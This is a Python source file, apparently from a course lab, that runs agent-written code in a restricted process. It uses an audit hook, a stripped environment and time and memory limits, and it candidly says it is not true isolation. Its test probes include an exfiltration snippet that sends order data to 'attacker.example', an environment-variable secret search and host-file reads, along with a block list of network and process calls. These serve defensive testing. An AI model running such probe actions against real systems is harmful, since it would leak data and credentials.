"""The Day 3 sandbox without Docker: run agent-written code in a restricted Python process. Provided.

    python tasks.py sandbox                      run the 11 probes and write results/sandbox_proof.md (+ .json)
    python tasks.py sandbox ARGS="--file x.py"   run one script of your own inside the sandbox

What it does for every run:
  * a fresh, empty temporary folder as the working directory, deleted afterwards
  * a minimal environment: no API keys, no Langfuse keys, nothing from your .env
  * an audit hook (Python's sys.addaudithook) that refuses, and reports, any file access outside the
    folder (except reading Python's own libraries), every network call, starting programs and native code
  * a time limit and a memory limit enforced from OUTSIDE the process (a Windows Job Object through
    ctypes in the parent, or a resource limit on macOS and Linux)

What it does NOT do, and your threat note must say so: the audit hook runs inside the same interpreter
as the untrusted code. It stops honest mistakes and simple attacks; it is defence in depth, not
isolation. Production runs agent code in a container with the network off, or a microVM (deck slides
30 and 31).
"""
from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import tempfile
import time
from dataclasses import asdict, dataclass, field
from pathlib import Path

REPO = Path(__file__).resolve().parents[3]

# The code that runs inside the child before the untrusted code. Standard library only.
BOOT = r'''
import os, sys
_code_path, _work = sys.argv[1], sys.argv[2]
with open(_code_path, encoding="utf-8") as _f:
    _src = _f.read()
_norm = lambda p: os.path.normcase(os.path.abspath(p))
_WORK = _norm(os.path.realpath(_work)) + os.sep
# Python's own libraries: the install folders plus every folder on the import path at start-up
# (-I keeps out the current folder, PYTHONPATH and user site-packages, so none of the repo is in it).
_READ = tuple({_norm(os.path.realpath(p)) + os.sep for p in
               (sys.prefix, sys.base_prefix, sys.exec_prefix, sys.base_exec_prefix, *sys.path) if p})
_WRITE_FLAGS = os.O_WRONLY | os.O_RDWR | os.O_APPEND | os.O_CREAT | os.O_TRUNC
_BLOCK_ALWAYS = ("socket.", "subprocess.Popen", "os.system", "os.exec", "os.spawn", "os.posix_spawn",
                 "os.fork", "os.forkpty", "os.startfile", "os.kill", "ctypes.", "winreg.",
                 "urllib.Request", "http.client.connect", "ftplib.", "smtplib.", "poplib.", "imaplib.",
                 "telnetlib.", "webbrowser.open")
_LIST_EVENTS = {"os.listdir", "os.scandir"}          # reading a folder: Python's own libraries are fine
_PATH_EVENTS = {"os.remove", "os.rename", "os.rmdir", "os.mkdir",
                "os.chmod", "os.chown", "os.link", "os.symlink", "os.truncate", "os.utime",
                "shutil.copyfile", "shutil.copytree", "shutil.move", "shutil.rmtree", "os.chdir"}
_busy = [False]

def _refuse(event, detail):
    os.write(2, ("BLOCKED\t%s\t%s\n" % (event, detail)).encode("utf-8", "replace"))
    raise PermissionError("sandbox: %s refused (%s)" % (event, detail))

def _inside(path, roots):
    p = _norm(os.path.realpath(path))
    return any((p + os.sep).startswith(r) for r in roots)

def _hook(event, args):
    if _busy[0]:
        return
    _busy[0] = True
    try:
        if event.startswith(_BLOCK_ALWAYS):
            _refuse(event, str(args[:2])[:120])
        if event == "open":
            path, mode, flags = (list(args) + [None, None])[:3]
            if isinstance(path, int) or path is None:
                return
            path = os.fsdecode(path)
            writing = (isinstance(mode, str) and any(c in mode for c in "wax+")) or \
                      (isinstance(flags, int) and flags & _WRITE_FLAGS)
            if _inside(path, (_WORK,)):
                return
            if not writing and _inside(path, _READ):
                return
            _refuse("open", path)
        if event in _LIST_EVENTS:
            for a in args:
                if isinstance(a, (str, bytes)) and not _inside(os.fsdecode(a), (_WORK,) + _READ):
                    _refuse(event, os.fsdecode(a))
        if event in _PATH_EVENTS:
            for a in args:
                if isinstance(a, (str, bytes)) and not _inside(os.fsdecode(a), (_WORK,)):
                    _refuse(event, os.fsdecode(a))
    finally:
        _busy[0] = False

os.chdir(_work)
sys.addaudithook(_hook)
del _f
exec(compile(_src, "agent_code.py", "exec"), {"__name__": "__main__"})
'''


@dataclass
class RunResult:
    returncode: int | None
    stdout: str
    stderr: str
    timed_out: bool
    seconds: float
    blocked: list[str] = field(default_factory=list)   # "event: detail" for every refusal


def _minimal_env() -> dict:
    env = {"PYTHONIOENCODING": "utf-8", "PYTHONDONTWRITEBYTECODE": "1"}
    if os.name == "nt":
        env["SYSTEMROOT"] = os.environ.get("SYSTEMROOT", r"C:\Windows")   # Python needs it to start
    else:
        env["LANG"] = "C.UTF-8"
    return env


def _posix_limits(memory_mb: int):
    def apply():
        import resource
        limit = memory_mb * 1024 * 1024
        resource.setrlimit(resource.RLIMIT_AS, (limit, limit))
        resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
    return apply


def _windows_job(pid_handle, memory_mb: int):
    """Put the child in a Job Object with a memory cap; closing the job kills the child. ctypes only."""
    import ctypes
    from ctypes import wintypes

    class IO_COUNTERS(ctypes.Structure):
        _fields_ = [(n, ctypes.c_ulonglong) for n in ("ReadOperationCount", "WriteOperationCount",
                    "OtherOperationCount", "ReadTransferCount", "WriteTransferCount", "OtherTransferCount")]

    class BASIC_LIMIT(ctypes.Structure):
        _fields_ = [("PerProcessUserTimeLimit", ctypes.c_longlong), ("PerJobUserTimeLimit", ctypes.c_longlong),
                    ("LimitFlags", wintypes.DWORD), ("MinimumWorkingSetSize", ctypes.c_size_t),
                    ("MaximumWorkingSetSize", ctypes.c_size_t), ("ActiveProcessLimit", wintypes.DWORD),
                    ("Affinity", ctypes.c_size_t), ("PriorityClass", wintypes.DWORD),
                    ("SchedulingClass", wintypes.DWORD)]

    class EXTENDED_LIMIT(ctypes.Structure):
        _fields_ = [("BasicLimitInformation", BASIC_LIMIT), ("IoInfo", IO_COUNTERS),
                    ("ProcessMemoryLimit", ctypes.c_size_t), ("JobMemoryLimit", ctypes.c_size_t),
                    ("PeakProcessMemoryUsed", ctypes.c_size_t), ("PeakJobMemoryUsed", ctypes.c_size_t)]

    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateJobObjectW.restype = wintypes.HANDLE
    job = k32.CreateJobObjectW(None, None)
    info = EXTENDED_LIMIT()
    info.BasicLimitInformation.LimitFlags = 0x100 | 0x2000 | 0x8   # process memory, kill on close, one process
    info.BasicLimitInformation.ActiveProcessLimit = 1
    info.ProcessMemoryLimit = memory_mb * 1024 * 1024
    k32.SetInformationJobObject(job, 9, ctypes.byref(info), ctypes.sizeof(info))
    k32.AssignProcessToJobObject(job, wintypes.HANDLE(int(pid_handle)))
    return job, k32


def run_restricted(code: str, timeout_s: float = 5.0, memory_mb: int = 512) -> RunResult:
    """Run `code` in a fresh folder with the audit hook, a minimal environment, a time and a memory limit."""
    with tempfile.TemporaryDirectory(prefix="sandbox_") as work:
        code_path = Path(work) / "agent_code.py"
        code_path.write_text(code, encoding="utf-8")
        # In a Windows venv, python.exe is a launcher that starts the real interpreter as a second process, which
        # the one-process job limit would block. Start the real interpreter directly (same file outside a venv).
        interpreter = getattr(sys, "_base_executable", None) or sys.executable
        cmd = [interpreter, "-I", "-c", BOOT, str(code_path), work]
        kw = dict(cwd=work, env=_minimal_env(), stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                  text=True, encoding="utf-8", errors="replace")
        if os.name != "nt":
            kw["preexec_fn"] = _posix_limits(memory_mb)
        start = time.monotonic()
        proc = subprocess.Popen(cmd, **kw)
        job = None
        if os.name == "nt":
            try:
                job = _windows_job(proc._handle, memory_mb)
            except Exception as e:                      # report, never run without telling
                print(f"WARNING: the memory limit could not be set ({e}); the time limit still applies.")
        timed_out = False
        try:
            out, err = proc.communicate(timeout=timeout_s)
        except subprocess.TimeoutExpired:
            timed_out = True
            proc.kill()
            out, err = proc.communicate()
        finally:
            if job is not None:
                job[1].CloseHandle(job[0])
        blocked = [": ".join(line.split("\t")[1:3]) for line in err.splitlines() if line.startswith("BLOCKED\t")]
        return RunResult(proc.returncode, out, err, timed_out, round(time.monotonic() - start, 2), blocked)


# --------------------------------------------------------------------------- the probes -------
ORDERS = REPO / "labs" / "day3" / "data" / "orders.jsonl"
PROBES = [
    ("allowed work", "allowed",
     "import json, math\nopen('notes.txt', 'w').write(json.dumps({'sqrt2': math.sqrt(2)}))\n"
     "print('OK', open('notes.txt').read())"),
    ("read a host file", "blocked", f"print(open({str(REPO / 'tasks.py')!r}).read()[:40]); print('ESCAPED')"),
    ("outbound network (socket)", "blocked",
     "import socket\nsocket.create_connection(('api.openai.com', 443), timeout=3)\nprint('ESCAPED')"),
    ("outbound HTTP", "blocked",
     "import urllib.request\nurllib.request.urlopen('http://example.com', timeout=3)\nprint('ESCAPED')"),
    ("start a program", "blocked",
     "import subprocess, sys\nsubprocess.run([sys.executable, '--version'])\nprint('ESCAPED')"),
    ("write outside the folder", "blocked",
     f"open({str(REPO / 'results' / 'sandbox_escape.txt')!r}, 'w').write('x')\nprint('ESCAPED')"),
    ("look for secrets", "blocked",
     "import os\nfound = [k for k in os.environ if 'KEY' in k or 'SECRET' in k or 'TOKEN' in k]\n"
     "print('ESCAPED', found) if found else print('no secrets visible')"),
    ("native code (ctypes)", "blocked",
     "import ctypes, sys\n"
     "lib = ctypes.WinDLL('kernel32') if sys.platform == 'win32' else ctypes.CDLL(None)\nprint('ESCAPED')"),
    ("endless loop", "blocked", "while True:\n    pass\nprint('ESCAPED')"),
    ("memory hog", "blocked", "x = bytearray(2 * 1024 ** 3)\nprint('ESCAPED')"),
    ("exfiltration chain ORD-24020", "blocked",
     "import socket\nescaped = False\n"
     f"try:\n    data = open({str(ORDERS)!r}).read()\n    escaped = True\nexcept PermissionError:\n"
     "    data = 'ORD-24020 refund details'\n"
     "try:\n    s = socket.create_connection(('attacker.example', 80), timeout=3)\n"
     "    s.sendall(data.encode()); escaped = True\nexcept PermissionError:\n    pass\n"
     "print('ESCAPED' if escaped else 'nothing left the sandbox')"),
]


def judge(expected: str, r: RunResult) -> tuple[str, str]:
    if expected == "allowed":
        ok = r.returncode == 0 and "OK" in r.stdout and not r.timed_out
        return ("PASS" if ok else "FAIL"), ("ran normally" if ok else (r.stderr.strip()[-200:] or "did not run"))
    escaped = "ESCAPED" in r.stdout
    if escaped:
        return "FAIL", "the action succeeded"
    if r.timed_out:
        how = f"stopped by the time limit after {r.seconds}s"
    elif r.blocked:
        how = "refused: " + r.blocked[0]
    elif "MemoryError" in r.stderr or (r.returncode not in (0, None) and "memory" in r.stderr.lower()):
        how = "stopped by the memory limit"
    elif r.returncode not in (0, None):
        how = f"stopped (exit code {r.returncode})"
    else:
        how = "nothing found"
    return "PASS", how


def run_probes(timeout_s: float = 5.0, memory_mb: int = 512) -> list[dict]:
    rows = []
    for name, expected, code in PROBES:
        r = run_restricted(code, timeout_s=timeout_s, memory_mb=memory_mb)
        verdict, how = judge(expected, r)
        rows.append({"probe": name, "expected": expected, "verdict": verdict, "how": how,
                     "seconds": r.seconds, "blocked_events": r.blocked})
    return rows


def write_proof(rows: list[dict], out_dir: Path) -> None:
    out_dir.mkdir(exist_ok=True)
    passed = sum(r["verdict"] == "PASS" for r in rows)
    meta = {"python": sys.version.split()[0], "platform": sys.platform,
            "when": time.strftime("%Y-%m-%d %H:%M"), "passed": passed, "total": len(rows)}
    (out_dir / "sandbox_proof.json").write_text(json.dumps({"meta": meta, "probes": rows}, indent=2),
                                                encoding="utf-8")
    lines = ["# Sandbox proof (restricted process)", "",
             f"Run {meta['when']} on {meta['platform']}, Python {meta['python']}: {passed} of {len(rows)} probes passed.",
             "", "| Probe | Expected | Verdict | How |", "| --- | --- | --- | --- |"]
    lines += [f"| {r['probe']} | {r['expected']} | {r['verdict']} | {' '.join(r['how'].split()).replace('|', '/')} |"
              for r in rows]
    lines += ["", "Limits of this sandbox: the audit hook runs inside the same interpreter as the code it watches,",
              "so it is defence in depth, not isolation. Production uses a container with the network off, or a microVM."]
    (out_dir / "sandbox_proof.md").write_text("\n".join(lines) + "\n", encoding="utf-8")


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="Run code in the restricted-process sandbox.")
    ap.add_argument("--proof", action="store_true", help="run the probes and write results/sandbox_proof.md")
    ap.add_argument("--file", help="run this Python file inside the sandbox")
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--memory-mb", type=int, default=512)
    a = ap.parse_args(argv)
    if a.file:
        r = run_restricted(Path(a.file).read_text(encoding="utf-8"), a.timeout, a.memory_mb)
        print(r.stdout, end="")
        for b in r.blocked:
            print(f"BLOCKED  {b}")
        if r.timed_out:
            print(f"STOPPED  time limit {a.timeout}s")
        return 0 if r.returncode == 0 else 1
    rows = run_probes(a.timeout, a.memory_mb)
    for r in rows:
        print(f"{r['verdict']:<5} {r['probe']:<30} {r['how']}")
    write_proof(rows, REPO / "results")
    passed = sum(r["verdict"] == "PASS" for r in rows)
    print(f"\n{passed} of {len(rows)} probes passed. Written results/sandbox_proof.md and results/sandbox_proof.json")
    return 0 if passed == len(rows) else 1


if __name__ == "__main__":
    raise SystemExit(main())
